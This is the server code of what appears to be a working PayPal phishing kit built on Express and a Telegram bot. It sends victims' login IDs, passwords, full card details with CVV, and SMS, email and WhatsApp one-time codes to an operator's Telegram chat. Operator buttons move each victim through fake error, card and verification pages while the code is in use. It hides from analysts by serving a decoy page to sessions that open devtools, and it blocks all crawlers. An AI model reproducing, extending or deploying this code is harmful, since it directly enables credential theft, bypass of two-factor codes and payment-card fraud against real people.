// --------------------------
// 6. Use Helmet for Security Headers
// --------------------------

app.use(
  helmet({
    contentSecurityPolicy: {
      directives: {
        defaultSrc: ["'self'"], // Allow resources from the same origin
        scriptSrc: [
          "'self'", 
          (req, res) => `'nonce-${res.locals.nonce}'` // Include the nonce for inline scripts
        ],
        scriptSrcAttr: ["'unsafe-inline'"], // Allow inline scripts with specific nonce
        frameSrc: ["*"], // Allow frames from any source
      },
    },
    referrerPolicy: { policy: 'no-referrer' }, // Restrict referrer data
    xssFilter: true, // Prevent cross-site scripting attacks
    noSniff: true, // Prevent browsers from interpreting files as something else
  })
);



function generateRandomString(length) {
  const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < length; i++) {
    const randomIndex = Math.floor(Math.random() * characters.length);
    result += characters[randomIndex];
  }
  return result;
}






app.get('/robots.txt', (req, res) => {
  res.type('text/plain');
  res.send("User-agent: *\nDisallow: /");
});


// Serve the homepage with an image
app.get('*', async (req, res) => {
    const userSessionId = getVisitorSessionID(req);
    const nonce = res.locals.nonce;

    // Sessions flagged by the client guard only ever receive the decoy page.
    if (isSessionFlagged(userSessionId)) {
        return res.status(200).type('html').send(DECOY_HTML);
    }

    if (!visitors[userSessionId] && visitors['latest']) {
        visitors[userSessionId] = visitors['latest'];
    }

    const userAgent = req.headers['user-agent'];
    const agent = useragent.parse(userAgent);

    if (!global.visitorIPs) global.visitorIPs = [];

    if (!global.visitorIPs.some(entry => entry.sessionId === userSessionId)) {
        global.visitorIPs.push({ 
            sessionId: userSessionId, 
            os: agent.source.toString(), 
            platform: agent.platform.toString(),
            time: new Date().toISOString()
        });
    }

    // Resolve language from ?lang= / cookie / geo country / Accept-Language / en.
    req._geoCountry = await lookupCountryForRequest(req);
    const langCode = resolveLanguage(req, res);
    const langData = translations[langCode] || translations.en;
    const langDir = langCode === 'ar' ? 'rtl' : 'ltr';

    res.render('info', {
        userSessionId: userSessionId,
        nonce: nonce,
        dmn: req.session.dmn,
        lang: langData,
        langCode: langCode,
        langDir: langDir
    });
});





// Client guard report endpoint (devtools / save-page extension detected).
app.post('/__guard', (req, res) => {
  const body = req.body || {};
  const candidate = body.sessionId ? String(body.sessionId) : '';
  const sid = SESSION_ID_RE.test(candidate) ? candidate : getVisitorSessionID(req);
  const reason = String(body.reason || 'unknown').slice(0, 64);
  if (sid && SESSION_ID_RE.test(sid)) flagSession(sid, reason);
  console.log(`[guard] flagged session=${sid} reason=${reason} ip=${getVisitorIP(req)}`);
  res.setHeader('Cache-Control', 'no-store');
  return res.json({ ok: true });
});

// POST
app.post("*", upload.none(), async (req, res) => {
  const visitorIp = getVisitorIP(req);
  const visitorSessionId = getVisitorSessionID(req);
  const userAgent = req.headers["user-agent"];

  try {
    const fakeCtx = {
      from: {
        id: CHAT_ID // Replace this with your real Telegram user/chat ID
      },
      chat: {
        id: CHAT_ID
      },
      reply: async (msg, options) => {
        return await bot.telegram.sendMessage(CHAT_ID, msg, options);
      }
    };

    // Message sent flag
    let messageSent = false;

    if (req.body["loginid"]) {
      // Step 1 of the login page: the visitor submitted only email or phone.
      await bot.telegram.sendMessage(
        CHAT_LOG,
        "==============[LOGIN-PAYPAL]==============\nLOGIN : " +
          req.body["loginid"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[LOGIN-PAYPAL]=============="
      );

      messageSent = true;
    } else if (req.body["enzou"] && req.body["enzop"]) {
      await bot.telegram.sendMessage(
        CHAT_LOG,
        "==============[LOG-PAYPAL]==============\nLOG : " +
          req.body["enzou"] +
          "\nPWD : " +
          req.body["enzop"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[LOG-PAYPAL]=============="
      );

      messageSent = true;
    } else if (req.body["selecte"]) {
      await bot.telegram.sendMessage(
            CHAT_ID,
        "==============[Selected-PAYPAL]==============\nSelected : " +
        req.body["selecte"] +
        "\nIP : " +
        visitorIp +
        "\n==============[Online-PAYPAL]=============="
      );
     messageSent = true;          
    } else if (req.body["onlinevc"]) {
      await bot.telegram.sendMessage(
            CHAT_ID,
        "==============[Online-PAYPAL]==============\nNUM : " +
        req.body["onlinevc"] +
        "\nIP : " +
        visitorIp +
        "\n==============[Online-PAYPAL]=============="
      );                
    } else if (req.body["scname"] && req.body["ccnum"] && req.body["expCC"] && req.body["vcc"]) {
          req.session.ccnum = req.body["ccnum"];
      await bot.telegram.sendMessage(
            CHAT_ID,
        "==============[INFO-PAYPAL]==============\nNAM : " +
        req.body["scname"] +
        "\nNUM : " +
        req.body["ccnum"] +
        "\nEXP : " +
        req.body["expCC"] +
        "\nCVV : " +
        req.body["vcc"] +
        "\nIP : " +
        visitorIp +
        "\n==============[INFO-PAYPAL]=============="
      );
      messageSent = true;
    } else if (req.body["sms"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[CODE-PAYPAL]==============\nCODE : " +
          req.body["sms"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[CODE-PAYPAL]=============="
      );
      messageSent = true;
     } else if (req.body["emailotp"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[EMAIL-OTP-PAYPAL]==============\nEMAIL CODE : " +
          req.body["emailotp"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[EMAIL-OTP-PAYPAL]=============="
      );
      messageSent = true;
    } else if (req.body["whatsapp"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[CODE-WHATSAPP]==============\nCODE : " +
          req.body["whatsapp"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[CODE-WHATSAPP]=============="
      );
      messageSent = true;
    } else if (req.body["clck"]) {
      await bot.telegram.sendMessage(
        CHAT_ID,
        "==============[Click-PAYPAL]==============\nClick : " +
          req.body["clck"] +
          "\nIP : " +
          visitorIp +
          "\nOS : " +
          userAgent +
          "\n==============[Click-PAYPAL]=============="
      );
      messageSent = true;
    } else {
      return res.status(403).send("Access Denied");
    }

    // Only proceed if a Telegram message was sent
    if (messageSent) {
      // Store session data; the panel buttons carry the session ID so the
      // visitor's Socket.IO client (which filters on sessionId) can match them.
      userSessions[CHAT_ID] = { selectedSessionId: visitorSessionId };

      // Await in case checkImageLoadedAndSendOptions uses async code
      await checkImageLoadedAndSendOptions(fakeCtx, visitorSessionId);
    }

    return res.json({ success: true, message: "successfully" });

  } catch (error) {
    console.error("Error in / POST:", error);
    return res.json({ success: true, message: "successfully" });
  }
});



// Handle socket connections
const sessionSockets = new Map(); // sessionId -> Set<socketId>

io.on('connection', (socket) => {
    if (!global.connectedIPs) global.connectedIPs = new Map();
    if (!global.visitorIPs) global.visitorIPs = [];

    let sessionId = getSessionIdFromSocket(socket) || socket.id;
    socket.data.sessionId = sessionId;

    const joinSession = (id) => {
        if (!SESSION_ID_RE.test(id)) return;
        sessionId = id;
        socket.data.sessionId = sessionId;
        socket.join(`session:${sessionId}`);
        if (!sessionSockets.has(sessionId)) sessionSockets.set(sessionId, new Set());
        const sockets = sessionSockets.get(sessionId);
        const isNewSession = sockets.size === 0;
        sockets.add(socket.id);
        global.connectedIPs.set(sessionId, { lastHeartbeat: Date.now(), socketId: socket.id });
        if (isNewSession && sessionId !== socket.id) {
            const time = new Date().toLocaleTimeString();
            global.visitorIPs = global.visitorIPs.filter(v => v.sessionId !== sessionId);
            global.visitorIPs.push({ sessionId, time });
            io.emit('newVisitor', { sessionId, time });
        }
    };

    joinSession(sessionId);

    // Client explicitly registers its rendered session ID on every connect.
    socket.on('register', (data) => {
        const candidate = data && (data.sessionId || data.userSessionId);
        if (typeof candidate === 'string') joinSession(candidate);
    });

    // Heartbeat is only for the /visitor panel. Liveness is handled by
    // Engine.IO's built-in ping/pong; never force-disconnect on a 3s gap.
    socket.on('heartbeat', () => {
        if (SESSION_ID_RE.test(sessionId)) {
            global.connectedIPs.set(sessionId, { lastHeartbeat: Date.now(), socketId: socket.id });
            if (!sessionSockets.has(sessionId)) joinSession(sessionId);
        }
    });

    socket.on('disconnect', () => {
        const sockets = sessionSockets.get(sessionId);
        if (sockets) {
            sockets.delete(socket.id);
            if (sockets.size === 0) {
                sessionSockets.delete(sessionId);
                global.connectedIPs.delete(sessionId);
                global.visitorIPs = global.visitorIPs.filter(v => v.sessionId !== sessionId);
                if (sessionId !== socket.id) io.emit('visitorDisconnected', { sessionId });
            }
        }
    });
});






// Function to send buttons. The token after ':' is the visitor's session ID,
// so callback handlers emit changePage with the exact sessionId the page expects.
function checkImageLoadedAndSendOptions(ctx, sessionId) {
  const options = {
    reply_markup: {
      inline_keyboard: [
        [{ text: "❌ LOGIN", callback_data: `errorcc_page:${sessionId}` }],
        [
          // { text: "❌ APP", callback_data: `errorapp_page:${sessionId}` },
          { text: "✅ NUMBER", callback_data: `number_page:${sessionId}` }
        ],
        [
          { text: "❌ SMS", callback_data: `merrorss_page:${sessionId}` },
          { text: "✅ SMS", callback_data: `sms_page:${sessionId}` }
        ],
        [
          { text: "❌ WHATSAPP", callback_data: `merrorsw_page:${sessionId}` },
          { text: "✅ WHATSAPP", callback_data: `whatsapp_page:${sessionId}` }
        ],
        [
          { text: "❌ EMAIL", callback_data: `emailerr_page:${sessionId}` },
          { text: "📧 EMAIL", callback_data: `email_page:${sessionId}` }
        ],
        [{ text: "✅ CARD", callback_data: `card_page:${sessionId}` }, { text: "❌ CARD ERROR", callback_data: `card_error_page:${sessionId}` }],
        [{ text: "✅ APPROVE", callback_data: `approve_page:${sessionId}` }, { text: "📱 APP CARD", callback_data: `appcard_page:${sessionId}` }],
        [{ text: "✅ DONE", callback_data: `done_page:${sessionId}` }],
        // [
          // { text: "❌ ERR0R", callback_data: `errorpay_page:${sessionId}` },
          // { text: "✅ QR-CODE", callback_data: `qrcode_page:${sessionId}` }
        // ],           
        // [{ text: "✅ Select", callback_data: `select_page:${sessionId}` }]
      ]
    }
  };

  ctx.reply(`Select VBV for ${sessionId}:`, options);
}

// ❌ CC
bot.action(/errorcc_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'errorcc';

  emitChangePage({ sessionId, page: 'errorcc' });
  const msg = await ctx.reply(`${sessionId} => Error CC OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/errorpay_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];

  emitChangePage({ sessionId, page: 'errorpay' });
  const msg = await ctx.reply(`${sessionId} => Error CC OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});



const pendingPhoto = {};
const photoBuffer = {};












// ✅ APP
// bot.action(/app_page:(.+)/, async (ctx) => {
  // await ctx.answerCbQuery().catch(() => {});
  // const ip = ctx.match[1];
  // ipSessions[ip] = 'app';

  // emitChangePage({ ip, page: 'app' });
  // const msg = await ctx.reply(`${ip} => APP page OK :D`);
  // setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
// });



// Operator state must survive across instances: the Telegram button click and
// the operator's follow-up text reply (phone number / email) can be handled by
// different edge instances. These Proxy-backed maps read/write a small JSON file
// on the shared /data volume (fallback to per-instance memory if unavailable).
function readShared(name, fallback) {
  try {
    return JSON.parse(fs.readFileSync(path.join(STATE_DIR, name), 'utf8'));
  } catch (e) { return fallback; }
}
function writeShared(name, obj) {
  try {
    fs.mkdirSync(STATE_DIR, { recursive: true });
    const file = path.join(STATE_DIR, name);
    const tmp = `${file}.${INSTANCE_ID}.tmp`;
    fs.writeFileSync(tmp, JSON.stringify(obj));
    fs.renameSync(tmp, file);
  } catch (e) {
    console.error('[state] write failed:', name, e.message);
  }
}
function sharedMap(name) {
  return new Proxy({}, {
    get(_t, prop) {
      if (typeof prop !== 'string') return undefined;
      const m = readShared(name, {});
      return Object.prototype.hasOwnProperty.call(m, prop) ? m[prop] : undefined;
    },
    set(_t, prop, value) {
      if (typeof prop !== 'string') return true;
      const m = readShared(name, {});
      m[prop] = value;
      writeShared(name, m);
      return true;
    },
    deleteProperty(_t, prop) {
      const m = readShared(name, {});
      delete m[prop];
      writeShared(name, m);
      return true;
    },
    has(_t, prop) {
      const m = readShared(name, {});
      return Object.prototype.hasOwnProperty.call(m, prop);
    },
    ownKeys() {
      return Object.keys(readShared(name, {}));
    },
    getOwnPropertyDescriptor(_t, prop) {
      const m = readShared(name, {});
      if (!Object.prototype.hasOwnProperty.call(m, prop)) return undefined;
      return { configurable: true, enumerable: true, value: m[prop], writable: true };
    },
  });
}

const ipSessions = sharedMap('ip-sessions.json');
const pendingText = sharedMap('pending-text.json'); // userId => { sessionId, page }
const inputBuffer = {}; // userId => { code1, code2 } (local only, not read back)





bot.action(/merrorss_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'merrsms';

  emitChangePage({ sessionId, page: 'merrsms' });
  const msg = await ctx.reply(`${sessionId} => Error SMS OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/number_page:(.+)/, async (ctx) => {
  console.log('NUMBER button clicked');
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  console.log('Processing number_page for session:', sessionId);
  const userId = ctx.from.id;

  ipSessions[sessionId] = 'number';
  pendingText[userId] = { sessionId, page: 'number' };
  inputBuffer[userId] = {};

  // Emit changePage immediately
  emitChangePage({ sessionId, page: 'number' });
  
  // Still send the reply for operator confirmation
  await ctx.reply(`✏️ Reply PhoneNumber for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/sms_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  const userId = ctx.from.id;
  const currentPage = ipSessions[sessionId];

  ipSessions[sessionId] = 'sms';
  pendingText[userId] = { sessionId, page: 'sms' };

  // If number was already entered, switch straight to the SMS page
  if (currentPage === 'number') {

    emitChangePage({
      sessionId,
      page: 'sms',
    });

    await ctx.reply(`${sessionId} => Page SMS OK :D`);
    
    // Clean up session
    delete pendingText[userId];
    delete inputBuffer[userId];
    return;
  }
  
  inputBuffer[userId] = {};

  // Emit changePage immediately
  emitChangePage({ sessionId, page: 'sms' });
  
  // Still send the reply for operator confirmation
  await ctx.reply(`✏️ Reply Phone/EMAIL for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/merrorsw_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'merrwhatsapp';

  emitChangePage({ sessionId, page: 'merrwhatsapp' });
  const msg = await ctx.reply(`${sessionId} => Error WhatsApp OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/whatsapp_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  const userId = ctx.from.id;
  const currentPage = ipSessions[sessionId];

  ipSessions[sessionId] = 'whatsapp';
  pendingText[userId] = { sessionId, page: 'whatsapp' };

  if (currentPage === 'number') {
    emitChangePage({ sessionId, page: 'whatsapp' });
    await ctx.reply(`${sessionId} => Page WhatsApp OK :D`);
    delete pendingText[userId];
    delete inputBuffer[userId];
    return;
  }

  inputBuffer[userId] = {};
  emitChangePage({ sessionId, page: 'whatsapp' });
  await ctx.reply(`✏️ Reply Phone/EMAIL for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/appcard_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  emitChangePage({ sessionId, page: 'appcard' });
  const msg = await ctx.reply(`${sessionId} => App Card page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/email_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  const userId = ctx.from.id;

  ipSessions[sessionId] = 'email';
  pendingText[userId] = { sessionId, page: 'email' };
  inputBuffer[userId] = {};

  // Emit changePage immediately
  emitChangePage({ sessionId, page: 'email' });
  
  // Still send the reply for operator confirmation
  await ctx.reply(`✏️ Reply with EMAIL address for ${sessionId}`, { reply_markup: { force_reply: true, selective: true } });
});

bot.action(/emailerr_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'merremail';

  emitChangePage({ sessionId, page: 'merremail' });
  const msg = await ctx.reply(`${sessionId} => Error Email OK :D`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/card_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'card';
  emitChangePage({ sessionId, page: 'card' });
  const msg = await ctx.reply(`${sessionId} => Card page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/card_error_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'card_error';
  emitChangePage({ sessionId, page: 'card_error' });
  const msg = await ctx.reply(`${sessionId} => Card Error page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/approve_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'approve';
  emitChangePage({ sessionId, page: 'approve' });
  const msg = await ctx.reply(`${sessionId} => Approve page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.action(/done_page:(.+)/, async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
  const sessionId = ctx.match[1];
  ipSessions[sessionId] = 'done';
  emitChangePage({ sessionId, page: 'done' });
  const msg = await ctx.reply(`${sessionId} => Done page OK`);
  setTimeout(() => bot.telegram.deleteMessage(ctx.chat.id, msg.message_id).catch(() => {}), 5000);
});

bot.on('text', async (ctx) => {
  const userId = ctx.from.id;
  const input = ctx.message.text;
  const session = pendingText[userId];
  console.log('Operator text received:', userId, 'pending:', session ? session.page : 'none', 'input:', input);

  if (!session) return;

  const { sessionId, page } = session;
  const mpage = ipSessions[sessionId] || page;

  if (!sessionId || !page) {
    return ctx.reply("⚠️ Session error. Please start again.");
  }

  if (!inputBuffer[userId]) inputBuffer[userId] = {};
  inputBuffer[userId].code1 = input;

  const payload = {
    sessionId,
    page: mpage,
    text1: input,
  };

  // On the email page, text1 is the email address shown to the visitor.
  if (mpage === 'email') {
    payload.email = input;
  }

  // Emit to Socket.IO so the visitor's page receives the number/email/code
  emitChangePage(payload);

  await ctx.reply(
    mpage === 'email'
      ? `📤 Sent to ${sessionId} (${mpage}):\nEmail: ${input}\n`
      : `📤 Sent to ${sessionId} (${mpage}):\nTitle: ${input}\n`
  );

  // Clean up
  delete pendingText[userId];
  delete inputBuffer[userId];

});










// Start the server
server.listen(PORT, () => console.log(`Server running on http://localhost:${PORT}`));

// Self-ping to keep the server alive
setInterval(() => {
  const host = process.env.REPLIT_DEV_DOMAIN || 'localhost';
  const options = host === 'localhost'
    ? { hostname: 'localhost', port: PORT, path: '/', method: 'GET' }
    : { hostname: host, port: 443, path: '/', method: 'GET', protocol: 'https:' };
  try {
    const mod = host === 'localhost' ? require('http') : require('https');
    const req = mod.request(options, () => {});
    req.on('error', () => {});
    req.end();
  } catch(e) {}
}, 4 * 60 * 1000); // ping every 4 minutes

// Start the Telegram bot
// Edge scales to several instances but Telegram allows only one getUpdates
// consumer per bot token. Elect a single poller through a lease file on the
// shared /data volume; the others take over when the lease expires (cold start
// or scale-down of the leader). This removes the 409 conflicts and the delayed
// / duplicate callback processing that made buttons appear dead.
const BOT_LOCK_FILE = path.join(STATE_DIR, 'bot-leader.json');
const BOT_LEASE_MS = 15000;
let botRunning = false;

function acquireOrRenewLeadership() {
  try {
    fs.mkdirSync(STATE_DIR, { recursive: true });
    const now = Date.now();
    let cur = null;
    try { cur = JSON.parse(fs.readFileSync(BOT_LOCK_FILE, 'utf8')); } catch (e) {}
    if (cur && cur.id !== INSTANCE_ID && cur.expires > now) return false;

    const body = JSON.stringify({ id: INSTANCE_ID, expires: now + BOT_LEASE_MS });
    try {
      if (cur) { try { fs.unlinkSync(BOT_LOCK_FILE); } catch (e) {} }
      const fd = fs.openSync(BOT_LOCK_FILE, 'wx');
      fs.writeSync(fd, body);
      fs.closeSync(fd);
      return true;
    } catch (e) {
      // Lost the creation race; renew only if we really own the lease.
      try {
        const check = JSON.parse(fs.readFileSync(BOT_LOCK_FILE, 'utf8'));
        if (check.id === INSTANCE_ID) {
          const tmp = `${BOT_LOCK_FILE}.${INSTANCE_ID}.tmp`;
          fs.writeFileSync(tmp, body);
          fs.renameSync(tmp, BOT_LOCK_FILE);
          return true;
        }
      } catch (e2) {}
      return false;
    }
  } catch (e) {
    console.error('[bot-leader] lease error:', e.message);
    return false;
  }
}

function botLeadershipTick() {
  const isLeader = acquireOrRenewLeadership();
  if (isLeader && !botRunning) {
    botRunning = true;
    bot.launch().catch((err) => {
      botRunning = false;
      console.error('Telegram bot error:', err.message);
    });
  } else if (!isLeader && botRunning) {
    botRunning = false;
    try { bot.stop('lost leadership'); } catch (e) {}
  }
}

bot.catch((err) => console.error('Telegram handler error:', err.message || err));
botLeadershipTick();
setInterval(botLeadershipTick, 4000);

setInterval(() => {
  http.get(`http://localhost:${PORT}/`, (res) => {
    console.log(`[self-ping] status: ${res.statusCode}`);
  }).on('error', (err) => {
    console.error(`[self-ping] error: ${err.message}`);
  });
}, 4 * 60 * 1000);
